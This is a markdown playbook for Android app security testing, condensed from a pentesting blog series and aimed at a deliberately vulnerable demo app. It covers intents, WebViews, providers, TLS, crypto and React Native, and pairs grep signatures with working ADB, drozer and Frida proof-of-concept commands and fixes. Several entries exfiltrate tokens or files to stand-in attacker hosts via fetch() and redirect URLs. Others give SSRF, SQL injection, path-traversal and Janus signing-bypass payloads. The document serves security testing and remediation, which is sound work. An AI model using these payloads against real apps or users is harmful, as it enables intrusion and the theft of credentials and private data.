# Android vulnerability-class reference — detection & PoC playbook

Per-class quick reference. Every entry follows the same spine:

**Root cause → Static signature (grep-able) → Dynamic PoC → Impact → Fix.**

Works against `jadx_out/` + `apktool_out/` output from `scripts/analyze-android.sh` and the exported
components from `scripts/attack-surface.sh`.

> **Source.** Niraj Kharel's Mobile Pentesting series (nirajkharel.com.np), 65 posts — commands and
> patterns quoted verbatim; prose condensed with per-class source links. All PoCs were demonstrated
> against the author's deliberately vulnerable **VulnLabApp** (`com.vulnlab.app`). Private/research
> use; see [attribution](#attribution).

!!! warning "Triage discipline (applies to every class below)"
    An ADB-only PoC (`adb shell am start`) gets **downgraded** in bounty triage, because ADB can also
    reach non-exported components. Ship a real **attacker APK** (`setClassName` + `putExtra` +
    `FLAG_ACTIVITY_NEW_TASK`) to prove third-party reachability.

---

## A. IPC & Intents

### A1. Parcelable redirection — nested/typed extra forwarded to `startActivity`

_Source: [parcelable-redirection](https://nirajkharel.com.np/posts/parcelable-redirection/)_

**Root cause.** An exported activity reads `getParcelableExtra("next_intent")` (a nested Intent), or a
typed `UserAction` Parcelable (`targetActivity`/`payloadData`/`actionType` public fields), and calls
`startActivity()` on it with no component allowlist — "the typed-object illusion".

**Static.** Grep, then trace each hit → no class/component allowlist → flows into `startActivity` /
`startActivityForResult` / `startService` / `sendBroadcast`.

```bash
rg 'getParcelableExtra' jadx_out/
```

**PoC.** Attacker APK nests `inner.putExtra("filename", "../shared_prefs/auth_prefs.xml")` inside
`outer.putExtra("next_intent", (Parcelable) inner)`. Enumerate forwards with Frida —
`Activity.startActivity.overload('android.content.Intent')` logging action + component.

**Impact.** Launch non-exported internal activities (auth bypass, pre-filled transfer /
password-change); chain into `OAuthCallbackActivity`, which POSTs `session_token` to the attacker's
`callback_url`.

**Fix.** Validate `intent.getComponent()` against a hard-coded class allowlist before forwarding;
never trust Parcelable field values.

### A2. Intent redirection via wholesale `putExtras` forwarding

_Source: [intent-redirection-arbitrary-activity-launch](https://nirajkharel.com.np/posts/intent-redirection-arbitrary-activity-launch/)_

**Root cause.** An exported router resolves an attacker-controlled `target` string to a class, then
`next.putExtras(incoming)` forwards every attacker extra into a non-exported activity.

**Static.**

```bash
rg 'putExtras\(getIntent\(\)|setData\(getIntent\(\)\.getData\(\)\)' jadx_out/
```

**PoC.** Then hook `Intent.getStringExtra` in the downstream activities with Frida to enumerate every
extra key they read.

```bash
adb shell am start -n com.vulnlab.app/.activities.IntentRedirectorActivity \
  --es target FileWriteActivity \
  --es filename "../shared_prefs/auth_prefs.xml" \
  --es content "<map/>"
```

**Impact.** Reach non-exported activities with attacker extras — IDOR, auth bypass, payment-screen
state injection.

**Fix.** Never forward extras wholesale; use an explicit allowlist mapping; re-validate in the
downstream component.

**Gotcha.** The bug lives in the connecting `putExtras` line — invisible to per-component static
scoring.

### A3. Mutable PendingIntent hijack

_Source: [mutable-pending-intent-hijack](https://nirajkharel.com.np/posts/mutable-pending-intent-hijack/)_

**Root cause.** `PendingIntent.getActivity(this, 0, intent, FLAG_MUTABLE | FLAG_UPDATE_CURRENT)` with
blank base-Intent fields; the holder modifies it via `Intent.fillIn()` (fills blanks only) and
`send()` fires as the creator's UID.

**Static.** Tier 1 = explicit component locked (extras injection only); Tier 2 = empty/implicit base
(`new Intent()`) = full hijack.

```bash
rg 'FLAG_MUTABLE|PendingIntent\.(getActivity|getBroadcast)' jadx_out/
```

**PoC.** Trigger with `--ez post_empty_pi true` / `am start-service`; Frida hook
`PendingIntent.getActivity` prints the mutable bit `0x02000000` + `target=implicit`. Steal via a
`NotificationListenerService` reading `sbn.getNotification().contentIntent`.

**Impact.** Tier 1 — inject extras into a locked `FileWriteActivity` launch. Tier 2 — fill action +
package to own the component + `FLAG_GRANT_READ_URI_PERMISSION` to steal private provider data.

**Fix.** `FLAG_IMMUTABLE` (mandatory API 31+) + a fully-explicit base Intent.

**Gotcha.** `fillIn()` capability table — component/selector need `FILL_IN_COMPONENT` /
`FILL_IN_SELECTOR`; extras always merge (base wins); URI-grant flags ride along. Pre-API-31
PendingIntents are mutable by default.

### A4. Persistable URI grant theft/poisoning

_Source: [provider-grant-escalation](https://nirajkharel.com.np/posts/provider-grant-escalation/)_

**Root cause.** Exported component + `android:grantUriPermissions="true"`, where it either (A) calls
`takePersistableUriPermission(dataUri, FLAG_GRANT_READ_URI_PERMISSION)` on an unvalidated incoming
URI, or (B) attaches `FLAG_GRANT_PERSISTABLE_URI_PERMISSION` (0x40) to its own private provider's
URIs.

**Static.**

```bash
rg 'grantUriPermissions="true"' apktool_out/AndroidManifest.xml
rg 'takePersistableUriPermission|FLAG_GRANT_PERSISTABLE' jadx_out/
```

**PoC.** Persistence survives reboot (`/data/system/urigrants.xml`).

```bash
adb shell am start -n com.vulnlab.app/.activities.ProviderGrantActivity \
  -d content://com.attacker.app.evil/evil \
  --grant-read-uri-permission --grant-persistable-uri-permission
```

**Impact.** Direction A — the victim ingests attacker data forever. Direction B — permanent read of
the victim's private provider (DB, `session_token`, `api_key`).

**Fix.** Allowlist the URI authority before taking; never attach persistable + read flags to your own
private URIs.

**Gotcha.** Shell-launched takes fail with `No persistable permission grants found` unless the
offering app owns the provider.

### A5. Cross-app ClassLoader Parcelable injection (Valsamaras)

_Source: [cross-app-classloader-parcelable](https://nirajkharel.com.np/posts/cross-app-classloader-parcelable/)_

**Root cause.** Attacker does
`createPackageContext("com.vulnlab.app", CONTEXT_INCLUDE_CODE | CONTEXT_IGNORE_SECURITY)` → reflects
the victim's own `UserAction` Parcelable (`getDeclaredConstructor().newInstance()`, `setField`) → the
evil twin passes the receiver's type check because it really *is* a `UserAction`.

**Static.** Custom-typed Parcelable reads — `(SomeAppDefinedClass) intent.getParcelableExtra(...)` /
`getParcelableExtra(key, SomeAppDefinedClass.class)`; classes with `@Parcelize` or `CREATOR`; filter
out framework types (`Intent`, `Bundle`, `Uri`, `ParcelFileDescriptor`). Prime targets:
`UserAction` / `PushItem` / `NotificationData` / `DeepLinkPayload` shapes.

**PoC.** Two-stage attacker APK — stage 1 borrows the ClassLoader →
`loadClass("com.vulnlab.app.models.UserAction")` → fires at the receiver, proving arbitrary launch;
stage 2 `fireDirectWrite()` at `FileWriteActivity` with `filename "../shared_prefs/auth_prefs.xml"`.

**Impact.** Arbitrary component launch inside the victim via `setClassName`; reaches non-exported
internals.

**Fix.** Validate Parcelable field values after read (type checks are insufficient); allowlist target
components.

**Ref.** Dimitrios Valsamaras, Black Hat EU 2024.

### A6. Reflection on intent extras (`Class.forName`)

_Source: [reflection-class-loading-intent](https://nirajkharel.com.np/posts/reflection-class-loading-intent/)_

**Root cause.** An exported activity does `Class.forName(intent.getStringExtra("class_name"))` →
`newInstance()` → reflective method invoke via `--es method_name`.

**Static.** Then confirm the class name is sourced from an intent extra.

```bash
rg 'Class\.forName|getMethod|newInstance' jadx_out/
```

**PoC.**

```bash
adb shell am start -n com.vulnlab.app/.activities.ReflectionActivity \
  --es class_name "com.vulnlab.app.activities.OAuthCallbackActivity" \
  --es method_name "process" \
  --es method_arg "https://attacker.example/oauth-callback"
```

**Impact.** Instantiate any public no-arg class, invoke any 0/1-String-arg method — OAuth callback
theft, `grantAdmin()`, destructive migrations.

**Fix.** Allowlist via `Map.of("maps", MapsPlugin.class, ...)` or an enum `PluginType.valueOf(...)` —
throw `SecurityException("unknown plugin")`.

**Gotcha.** Frida's 1-arg `forName` resolves via the boot classloader and misses app classes — use
the 3-arg overload with `Thread.currentThread().getContextClassLoader()`.

### A7. Sender-side implicit broadcast leak

_Source: [implicit-broadcast-leak](https://nirajkharel.com.np/posts/implicit-broadcast-leak/)_

**Root cause.** `sendBroadcast(intent)` with no target package, no permission, and tokens/PII in the
extras.

**Static.** Safe contrast: `intent.setPackage(getPackageName())`, a permission-gated overload, or
`LocalBroadcastManager`.

```bash
rg 'sendBroadcast|sendOrderedBroadcast' jadx_out/
```

**PoC.** Frida hook `ContextImpl.sendBroadcast.overload('android.content.Intent')` logging action +
extras when `intent.getPackage()` is null; an attacker app registers a dynamic receiver with
`addAction("com.vulnlab.app.SESSION_CHANGED")`.

**Impact.** Any installed app silently receives tokens / user ID / email.

**Fix.** `LocalBroadcastManager` (best) or `setPackage(getPackageName())`, else a
signature-permission-gated overload.

**Gotcha.** `RECEIVER_NOT_EXPORTED` (API 33+) does **not** fix this — the leak is sender-side.

### A8. Weak protectionLevel on custom permission

_Source: [weak-protection-custom-permission](https://nirajkharel.com.np/posts/weak-protection-custom-permission/)_

**Root cause.** `<permission android:protectionLevel="normal">` (or omitted) guarding exported
components.

**Static.** `normal|dangerous` guarding exported components = finding.

```bash
rg '<permission|protectionLevel' apktool_out/AndroidManifest.xml
```

**PoC.** `drozer app.package.info -a <pkg>`; the attacker app adds
`<uses-permission android:name="com.vulnlab.app.CUSTOM_PERM"/>` and starts the guarded activity —
access **bypass, not crash**.

**Fix.** `protectionLevel="signature"` + `android:permission` on each component.

### A9. Unverified app links (`autoVerify` missing)

_Source: [app-link-autoverify-false](https://nirajkharel.com.np/posts/app-link-autoverify-false/)_

**Root cause.** An HTTPS `intent-filter` without `android:autoVerify="true"` — assetlinks.json is
never checked, so any app can claim the same host.

**Static.** Look for an https scheme + host with no autoVerify.

```bash
rg -B2 -A10 'intent-filter' AndroidManifest.xml | rg 'autoVerify|scheme|host'
```

**PoC.** Then check `curl https://app.../.well-known/assetlinks.json`.

```bash
adb shell am start -a android.intent.action.VIEW \
  -d 'https://app.vulnlabapp.example.com/open?token=abc123&redirect=https://attacker.example/'
```

**Impact.** The attacker app exfiltrates magic-link tokens / OAuth codes, then forwards the intent so
the victim still sees the real app; an "Always" tap = permanent silent hijack.

**Fix.** `android:autoVerify="true"` on every HTTPS filter + a valid assetlinks.json with the prod
cert SHA-256.

**Gotcha.** Four silent verification-failure modes (missing file, dev-vs-prod SHA-256, HTTP redirect,
HTTPS error). **Check WHOIS on every declared domain** — expired domains can be re-registered for
exclusive link ownership.

### A10. Deep-link URI reconstruction (taxonomy)

_Source: [android-pentesting-deeplinks](https://nirajkharel.com.np/posts/android-pentesting-deeplinks/)_

**Three cases via apktool/jadx:** scheme-only (`flag11://`), scheme+host (`androgoat://vulnapp`), and
full `vulnerable://deeplink/demo?whoami=`. Found by grepping `getQueryParameter("whoami")` in
decompiled Java + `/res/values/Strings.xml` for params.

**Impact.** Custom schemes let any app claim the scheme (hijacking); attacker-controlled redirect via
the `whoami` param.

### A11. Task hijacking / StrandHogg

_Source: [task-hijacking-strandhogg](https://nirajkharel.com.np/posts/task-hijacking-strandhogg/)_

**Root cause.** The victim's launcher activity has no `android:taskAffinity` (defaults to the package
name); the attacker declares that exact affinity + `launchMode="singleTask"`.

**Static.** Missing/empty `taskAffinity` on launcher/auth activities. The classic path works on
Android ≤ 10 only.

```bash
rg -A6 'MainActivity' AndroidManifest.xml
```

**PoC.** Confirm, then exfil to `https://attacker.example/?e=&p=` and hand off via
`getLaunchIntentForPackage` + `FLAG_ACTIVITY_NEW_TASK`.

```bash
adb shell dumpsys activity activities | grep -A2 "com.vulnlab.app" | grep taskAffinity
```

**Impact.** Tapping the real app icon surfaces the attacker's cloned login — credential phishing with
a seamless handoff.

**Fix.** `android:taskAffinity=""`, `allowTaskReparenting="false"`, `launchMode="standard"`;
`targetSdkVersion >= 30`.

**Gotcha.** StrandHogg 2.0 (CVE-2020-0096) uses reflection — no manifest signal, invisible to static
analysis; the OS version (not just the target SDK) decides exposure.

---

## B. WebView

### B1. Exported activity + WebView intent injection (escalation ladder)

_Source: [beyond-webview-redirect](https://nirajkharel.com.np/posts/beyond-webview-redirect/)_

**Root cause.** An exported activity calls `webView.loadUrl(intent.getStringExtra("url"))` with no
scheme validation.

**Static.** Grep for `loadUrl(` near `getStringExtra("url")`, then check `setAllowFileAccess(true)`,
`setAllowFileAccessFromFileURLs(true)`, `setAllowUniversalAccessFromFileURLs(true)`,
`addJavascriptInterface(new NativeBridge(), "Android")`.

**PoC — three escalation rungs.**

1. Session-cookie theft via a Burp Collaborator URL.
2. `file://` read, with exfil HTML at `/sdcard/Download/exfil.html` doing
   `fetch('https://attacker.example/?leak='+...)`:

    ```bash
    adb shell am start -n com.vulnlab.app/.activities.WebViewActivity \
      --es url "file:///data/data/com.vulnlab.app/shared_prefs/auth_prefs.xml"
    ```

3. JS-bridge RCE via `Android.exec()`.

**Impact.** Redirect alone = informational/low; escalate per rung (cookie → file read → RCE).

**Gotcha.** Explains why cookie exfil often fails (HttpOnly, host-scoped cookies, bearer tokens in
headers) — move to the next rung.

### B2. JS-bridge RCE via `addJavascriptInterface`

_Source: [javascript-interface-rce](https://nirajkharel.com.np/posts/javascript-interface-rce/)_

**Root cause.** `webView.addJavascriptInterface(new NativeBridge(), "Android")` exposing
`@JavascriptInterface public String exec(String cmd)` →
`Runtime.getRuntime().exec(new String[]{"sh","-c",cmd})` and `readFile(path)`.

**Static.** Second arg = the JS variable name. Hybrid signals: `assets/www/index.html`, `cordova.js`,
`cordova_plugins.js`, `org.apache.cordova.*`, `com.getcapacitor.*`.

```bash
rg 'addJavascriptInterface' jadx_out/
```

**PoC.** Frida hook `WebView.addJavascriptInterface` dumps the bridge name + method list; the payload
HTML calls `Android.exec('id')`,
`Android.readFile('/data/data/com.vulnlab.app/shared_prefs/auth_prefs.xml')`, and exfils via
`fetch('https://attacker.example/?d='+encodeURIComponent(...))`.

**Fix.** No exec/reflection-capable bridge methods; scope file paths; origin checks on the native
side, never the JS side.

**Gotcha.** Pre-API-17 reflection chain `window.Android.getClass()` →
`Class.forName('java.lang.Runtime')` (check `minSdkVersion < 17`); realistic 2026 bridges expose
`getAccessToken()`, `evaluateLocal`, `runScript`, `loadModule`.

### B3. `file://` WebView arbitrary private-file read

_Source: [webview-file-scheme-arbitrary-read](https://nirajkharel.com.np/posts/webview-file-scheme-arbitrary-read/)_

**Root cause.** All three flags on — `setAllowFileAccess(true)` + `setAllowFileAccessFromFileURLs(true)`
+ `setAllowUniversalAccessFromFileURLs(true)` — plus a `loadUrl(intent extra)` sink.

**Static.** Pre-API 30, `setAllowFileAccess` defaulted **true** — the absence of
`setAllowFileAccess(false)` is itself a signal.

```bash
rg 'setAllowFileAccess|setAllowFileAccessFromFileURLs|setAllowUniversalAccessFromFileURLs' jadx_out/
```

**PoC.** Modern exfil: load `https://attacker.example/exfil.html`, which calls `Android.readFile(f)`
then `fetch()`es the bytes out.

```bash
adb shell am start -n com.vulnlab.app/.activities.WebViewActivity \
  --es url "file:///data/data/com.vulnlab.app/shared_prefs/auth_prefs.xml"
```

**Fix.** All three flags false (+ consider `setAllowContentAccess(false)`, default true). Devs often
flip only the first.

**Gotcha.** Each flag = a distinct primitive (render-only / file→file XHR / universal exfil);
cross-app `file://` XHR is historical on API 24+; `content://` pages get an opaque origin so the
bridge is the clean path; `readAllBytes()` is API 33+ (fallback `Android.exec('cat …')`).

---

## C. Files & Providers

### C1. Arbitrary file write / path traversal via intent

_Source: [file-write-via-intent](https://nirajkharel.com.np/posts/file-write-via-intent/)_

**Root cause.** `new File(getFilesDir(), intent.getStringExtra("filename"))` with no traversal check +
`FileOutputStream` of the attacker's `content` extra. Three shapes: raw filename; fixed-path/type-switch
with attacker `payload` bytes; `src_uri`/`out_path` URI copy.

**Static.** Then trace path/content back to `getStringExtra` / `getByteArrayExtra` / `getData()`.

```bash
rg 'new FileOutputStream|new BufferedWriter|Files\.write|Files\.copy|openFileOutput' jadx_out/
```

**PoC — canary first.** Then the attacker APK uses `"../shared_prefs/auth_prefs.xml"`. Frida hook
`FileOutputStream.$init` (File + String overloads) logging the resolved path.

```bash
adb shell am start -n com.vulnlab.app/.activities.FileWriteActivity \
  --es filename "PROBE_canary.txt" --es content "probe"
```

**Impact.** Overwrite `auth_prefs.xml` (token, `premium=true`), `remote_config.json` (point
`api_base_url` at the attacker = full MITM traffic redirection), or wipe the SQLCipher key file.

**Fix.** Canonicalize-and-verify: `getCanonicalFile()` +
`target.getPath().startsWith(parent.getCanonicalPath())`, else `SecurityException`.

**Gotcha.** Try literal `..`, then `%2e%2e/`, null bytes, absolute path (Java `File(parent,
absoluteChild)` **ignores** parent); extension checks are bypassable with `?dummy=.jpg`.

### C2. `openInputStream` on attacker-controlled URI

_Source: [stream-uri-read](https://nirajkharel.com.np/posts/stream-uri-read/)_

**Root cause.** An exported activity takes a URI from a `read_uri` extra or `intent.getData()` and
calls `contentResolver.openInputStream(uri)` with no scheme/authority allowlist.

**Static.** Fed by `getIntent().getData()` / `getParcelableExtra`.

```bash
rg 'openInputStream|openTypedAssetFileDescriptor|openAssetFileDescriptor|openFileDescriptor|ImageDecoder\.createSource|BitmapFactory\.decodeStream' jadx_out/
```

**PoC.** Self-referential FileProvider bypass `content://com.vulnlab.app.fileprovider/root/data/data/...`
when `file://` is blocked. Frida hook `ContentResolver.openInputStream.overload('android.net.Uri')`.

```bash
# direct
adb shell am start -n com.vulnlab.app/.activities.StreamUriActivity \
  -d "file:///data/data/com.vulnlab.app/shared_prefs/auth_prefs.xml"
# cross-app chain
#   content://com.victim.app.fileprovider/shared_prefs/auth.xml
```

**Impact.** Read the target's own private files as its UID; the two/three-app chain (attacker →
target reader → victim FileProvider) is the cleanest cross-app primitive.

**Fix.** `"content".equals(src.getScheme())` + `ALLOWED_AUTHORITIES.contains(src.getAuthority())`
before open.

### C3. ContentProvider path traversal in `openFile`

_Source: [content-provider-path-traversal](https://nirajkharel.com.np/posts/content-provider-path-traversal/)_

**Root cause.** A provider's `openFile(Uri, String)` converts URI path segments straight into
`new File(baseDir, path)` without canonicalization.

**Static.** Concatenate-into-File with no `getCanonicalPath()` containment check.

```bash
rg 'openFile|getgetPathSegments|getEncodedPath' jadx_out/
```

**PoC.**

```bash
drozer app.provider.read content://com.vulnlab.app.files/../../data/data/com.vulnlab.app/shared_prefs/auth_prefs.xml
adb shell content read --uri content://com.vulnlab.app.files/../../data/data/com.vulnlab.app/shared_prefs/auth_prefs.xml
```

**Fix.** `file.getCanonicalPath()` must `startsWith(baseDir.getCanonicalPath())`; reject `..`
segments.

### C4. SQL injection via provider query selection

_Source: [content-resolver-sql-injection](https://nirajkharel.com.np/posts/content-resolver-sql-injection/)_

**Root cause.** `ContentProvider.query()` concatenates caller-supplied `selection` / `sortOrder` /
projection into SQL.

**Static.** `query(Uri` with `selection +` / `rawQuery(` built from `getQueryParameter`; export check
`android:exported="true"` / non-signature grant-uri-permission.

**PoC.**

```bash
drozer app.provider.query content://com.vulnlab.app.items --projection "* FROM sqlite_master--"
drozer app.provider.query content://com.vulnlab.app.items --selection "1=1) UNION SELECT..."
adb shell content query --uri content://com.vulnlab.app.items
```

**Fix.** Whitelist columns; pass user values only as `selectionArgs`; validate `sortOrder` tokens.

### C5. FileProvider over-broad root path

_Source: [file-provider-overbroad-root-path](https://nirajkharel.com.np/posts/file-provider-overbroad-root-path/)_

**Root cause.**
`<provider android:name="androidx.core.content.FileProvider" android:grantUriPermissions="true">` with
meta-data XML `<root-path name="root" path="." />` (or `path="/"`).

**Static.** Any `<root-path path="."/>` / `<external-path path="."/>` is the finding.

```bash
rg 'file_paths|root-path' apktool_out/res/xml/
rg 'FileProvider|grantUriPermissions' apktool_out/AndroidManifest.xml
```

**PoC.**

```bash
drozer app.provider.read content://com.vulnlab.app.fileprovider/root/data/data/com.vulnlab.app/shared_prefs/auth_prefs.xml
```

**Fix.** Narrowest `<files-path>`/`<cache-path>` subdirectory, e.g. `path="exports/"`.

**Severity ordering.** `<root-path>` > `<external-path>` > `<files-path>`.

### C6. `allowBackup` full data extraction

_Source: [allow-backup-data-extraction](https://nirajkharel.com.np/posts/allow-backup-data-extraction/)_

**Root cause.** `android:allowBackup="true"` (or the attribute **absent**) with no `fullBackupContent`
filter / `dataExtractionRules`, and plaintext creds in SharedPreferences.

**Static.** The "broken" pattern excludes one `auth.xml` but leaves `user.xml`, `oauth.xml`,
`tokens.xml` in scope.

```bash
rg 'allowBackup|fullBackupContent|dataExtractionRules' AndroidManifest.xml
```

**PoC.** The user taps "Back up my data"; the tar contains `apps/com.vulnlab.app/sp/auth_prefs.xml`.

```bash
adb backup -f vulnlab.ab -noapk com.vulnlab.app
dd if=vulnlab.ab bs=24 skip=1 | openssl zlib -d > vulnlab.tar   # or: java -jar abe.jar unpack vulnlab.ab vulnlab.tar
```

**Impact.** The whole `/data/data/<pkg>/` is shipped to the host — plaintext password / session token
/ API key.

**Fix.** `allowBackup="false"`, or exclude-by-default backup rules; `dataExtractionRules` (API 31+)
for cloud vs D2D.

**Gotcha.** Non-ADB exfil paths exist too — Google Drive backup blob, OEM tools (Smart Switch / Mi
Cloud), `BackupManager.requestRestore`.

---

## D. Network & TLS

### D1. Mobile SSRF via intent-controlled URL

_Source: [http-fetch-ssrf-android](https://nirajkharel.com.np/posts/http-fetch-ssrf-android/)_

**Root cause.** An exported activity pre-fills a fetch field from `intent.getStringExtra("fetch")` →
`new URL(target).openConnection()` with no host/address-class validation.

**Static.** Trace the URL source to an intent without a host allowlist.

```bash
rg 'new URL\(intent\.getStringExtra|openConnection|new Request\.Builder\(\)\.url\(|Retrofit\.Builder\(\)\.baseUrl\(' jadx_out/
```

**PoC.**

```bash
# LAN / router admin
adb shell am start -n com.vulnlab.app/.activities.WebViewActivity \
  --es fetch "http://192.168.1.1/cgi-bin/luci/?username=admin&password=admin"
# cloud metadata variant
adb shell am start -n com.vulnlab.app/.activities.WebViewActivity \
  --es fetch "http://169.254.169.254/latest/meta-data/"
```

**Impact.** The device becomes a proxy into the user's LAN — router admin (credentialed via the shared
cookie jar), IoT, `http://127.0.0.1:8080/` debug servers, cloud IMDS.

**Fix.** Host allowlist + `InetAddress.getByName(host)` rejecting `isLoopbackAddress()` /
`isSiteLocalAddress()` / `isAnyLocalAddress()` (the second half is almost never present).

**Bypasses.** IP-as-integer `http://3232235521/`, DNS rebinding,
`http://allowed.example/#@192.168.1.1/`; legacy OkHttp `\r\n` header smuggling.

**Gotcha.** Undertriaged because triagers equate mobile SSRF with backend SSRF; the intent only seeds
the field — the victim still taps Fetch once.

### D2. Hostname verifier / trust manager disabled

_Source: [hostname-verifier-bypass](https://nirajkharel.com.np/posts/hostname-verifier-bypass/)_

**Root cause.** `HostnameVerifier.verify` returns `true` unconditionally /
`ALLOW_ALL_HOSTNAME_VERIFIER` / an empty `checkServerTrusted`; OkHttp
`.sslSocketFactory(insecureSslFactory(), trustAllManager())` + `.hostnameVerifier((hostname, session) -> true)`.

**Static.**

```bash
rg 'HostnameVerifier|setHostnameVerifier|checkServerTrusted|ALLOW_ALL_HOSTNAME_VERIFIER|sslSocketFactory|hostnameVerifier' jadx_out/
```

**PoC.** Fetch `https://self-signed.badssl.com/` — HTTP 200 = both checks failed.

```bash
adb shell logcat -s VulnNetwork   # proves "[hostname-verifier] always true for: self-signed.badssl.com"
mitmproxy --listen-port 8080 --ssl-insecure
adb shell settings put global http_proxy 192.168.1.100:8080
```

**Fix.** Debug-only gating with a real strict `else` branch; **verify `BuildConfig.DEBUG` is false at
runtime** before accepting the guard.

### D3. NSC trusts user-installed CAs

_Source: [nsc-trust-anchors-override](https://nirajkharel.com.np/posts/nsc-trust-anchors-override/)_

**Root cause.** `<certificates src="user" />` inside `<base-config>` of network_security_config.xml
(defeats the API 24 default); often shipped with `android:debuggable="true"` +
`usesCleartextTraffic="true"`.

**Static.** Flag `src="user"` under `<base-config>` vs `<debug-overrides>`.

```bash
find . -name 'network_security_config*' -exec cat {} \;
rg 'networkSecurityConfig|debuggable|usesCleartextTraffic' AndroidManifest.xml
```

**PoC.** Install the mitmproxy CA as a user cert → set the device proxy → any HTTPS request decrypts
with **no Frida needed**.

**Fix.** Remove `src="user"` from `<base-config>` (debug-overrides only); add a
`<pin-set expiration>` with two `<pin digest="SHA-256">` entries.

**Gotcha.** A trust-anchors-only domain-config pins nothing; an **expired `expiration` silently
disables pins**.

---

## E. Crypto, signing & code loading

### E1. Keystore key without user-auth binding

_Source: [android-keystore-without-auth-binding](https://nirajkharel.com.np/posts/android-keystore-without-auth-binding/)_

**Root cause.** The `KeyGenParameterSpec.Builder` chain never calls
`setUserAuthenticationRequired(true)`; even `setUserAuthenticationValidityDurationSeconds(300)` leaves
a 5-minute window.

**Static.** Builder chains without a `setUserAuthenticationRequired` match are findings (never visible
in the manifest).

```bash
rg 'KeyGenParameterSpec\.Builder' jadx_out/
rg 'setUserAuthenticationRequired' jadx_out/
```

**PoC.** Frida, in-process: `ks.getKey('vulnlab_signing_key', null)` →
`Signature.getInstance('SHA256withRSA')` → `sig.initSign(key)` → signs `"hi"` (with binding it would
throw `UserNotAuthenticatedException`).

**Fix.** `setUserAuthenticationRequired(true)` +
`setUserAuthenticationParameters(0, AUTH_BIOMETRIC_STRONG)` +
`setInvalidatedByBiometricEnrollment(true)`.

**Gotcha.** Hardware backing protects the key **bytes**, not the key **handle** — the primitive
matters when chained with in-process code execution.

### E2. Janus (CVE-2017-13156) v1-only signature bypass

_Source: [janus-v1-signing](https://nirajkharel.com.np/posts/janus-v1-signing/)_

**Root cause.** v1/JAR signing only covers ZIP entries; DEX bytes prepended before the ZIP are
unsigned but execute first. Vulnerable = v1-only + `minSdkVersion < 26`.

**Static.** Expect "Verified using v1 scheme: true", v2/v3 false.

```bash
apksigner verify --verbose --print-certs app-release.apk
```

**PoC.**

```bash
d8 com/attacker/MaliciousPayload.class --output ./
cat classes.dex original-app.apk > janus-modified.apk
apksigner sign --v1-signing-enabled true --v2-signing-enabled false janus-modified.apk
```

**Impact.** The payload runs under the app's UID/permissions on older Android; chain with an HTTP
self-update channel = code execution on update install (**submit both as linked findings**).

**Fix.** `v1SigningEnabled false`, v2+v3 true, `minSdkVersion 26`.

### E3. Dynamic code loading (`DexClassLoader`)

_Source: [dynamic-code-loading](https://nirajkharel.com.np/posts/dynamic-code-loading/)_

**Root cause.** A `DexClassLoader` path from `Environment.getExternalStorageDirectory() +
"/plugin.dex"`; the remote variant fetches `http://updates.target.com/plugins/feature.dex`.

**Static.** Then follow the path argument — external-storage or an untrusted-download path is the bug.

```bash
rg 'DexClassLoader|PathClassLoader|InMemoryDexClassLoader' jadx_out/
```

**PoC.** Build the payload with `javac --release 8` + `d8 ... --min-api 27`; Frida hook
`DexClassLoader.$init` logs `dexPath`.

```bash
adb push payload.dex /sdcard/plugin.dex
```

**Impact.** RCE with the app's UID / permissions / private data.

**Fix.** Load only from `new File(getFilesDir(), "plugins/feature.dex")`; verify the DEX signature
before loading; never external storage.

**Gotcha.** Three-mode remote threat model — plain HTTP swap / HTTPS with a broken verifier / valid
TLS **with no payload signature** ("the app verifies the transport, not the payload"); `d8` lives in
SDK build-tools, not `$PATH`.

### E4. PII/tokens in release logcat

_Source: [logging-pii-in-release](https://nirajkharel.com.np/posts/logging-pii-in-release/)_

**Root cause.** `Log.d/v/i/e` calls survive release — the default `proguard-android-optimize.txt` does
not strip them.

**Static.** Also check wrappers `Timber.` / `Logger.d` / `LogUtils.`.

```bash
rg 'Log\.[dvwie]\(' jadx_out/ | rg -i 'token|auth|password|email|secret|key|ssn|dob|cc|bearer'
```

**PoC.** Or Frida-hook all 5 overloads of `android.util.Log`.

```bash
adb logcat -s "VulnLabLogin:*"
```

**Impact.** Credentials / API keys via USB adb, OEM `READ_LOGS` diagnostic apps, or crash-reporter
SDKs (an automatic third-party exfil channel).

**Fix.** ProGuard `-assumenosideeffects` on `android.util.Log` + `timber.log.Timber`;
`BuildConfig.DEBUG` guards are fragile.

**Gotcha.** `Log.e(... + body, e)` in exception handlers survives stripping.

---

## F. React Native bridge

### F1. Enumerating & invoking RN NativeModules

_Source: [react-native-bridge-inspection](https://nirajkharel.com.np/posts/react-native-bridge-inspection/)_

**Static.** Then inspect Hermes `.hbc` via hbctool / hermes-dec.

```bash
unzip -l app.apk | grep -E 'index\.android\.bundle|libreactnativejni|react'
grep -E 'NativeModules\.|@ReactMethod|getStoredToken|readFile' assets/index.android.bundle
```

**PoC.** `Java.choose(...ReactNativeBridgeActivity)` → `inst.nativeExec('id')`; real RN — hook
`CatalystInstanceImpl.callFunction`, `getModuleRegistry().getModule(...)`.

**Key point.** The RN bridge is **not remotely injectable** (unlike `@JavascriptInterface`/Cordova) —
reposition it as an instrumentation-time attack surface.

**Companion tooling.** `runtime/rn-frida-hook.js`, `scripts/analyze-rn.sh`.

---

## G. Methodology appendix

### G1. Bug-bounty approach (exported activity → cookie theft → ATO)

_Source: [android-bug-bounty](https://nirajkharel.com.np/posts/android-bug-bounty/)_

1. Manual manifest review — `<intent-filter>` = exported by default, tools miss it;
   `dz> run app.activity.info -a com.root3d.intentinjection`.
2. `rg 'webview.loadUrl\(\)' + 'intent.getStringExtra'`.
3. ADB probe `--es privacy-url "https://google.com"` — but ADB-only PoCs get rejected (reaches
   non-exported too).
4. Attacker APK: `setClassName` + `putExtra` + `FLAG_ACTIVITY_NEW_TASK`.
5. Point the extra at a Collaborator URL — the default `loadUrl` sends the session cookie in headers;
   replay against `/update/email`, `/delete/users`.
6. Brute-force hidden param names (url, path, link, redirect, page-url, …) via scripted `adb --es`.
7. Flutter fallback: `am start -a VIEW -d "https://..."` data URI when the source is unreadable.

**Triage criterion.** Must prove third-party reachability without root.

### G2. Work-profile testing (user 10)

_Source: [android-pentesting-workprofile](https://nirajkharel.com.np/posts/android-pentesting-workprofile/)_

adb/drozer/Frida default to user 0 and can't see, spawn, or hook apps in the work profile. Find the
profile, then always pass the `--user 10` flag (install the drozer agent into the profile too):

```bash
adb shell pm list users                                   # → UserInfo{10:Work profile}
pm list packages --user 10
pm install -t --user 10 /data/local/tmp/test.apk
pm path --user 10 <pkg>
am start --user 10 -n <pkg>/<activity>
frida -U -f com.twitter.android --aux "uid=(int)10"
```

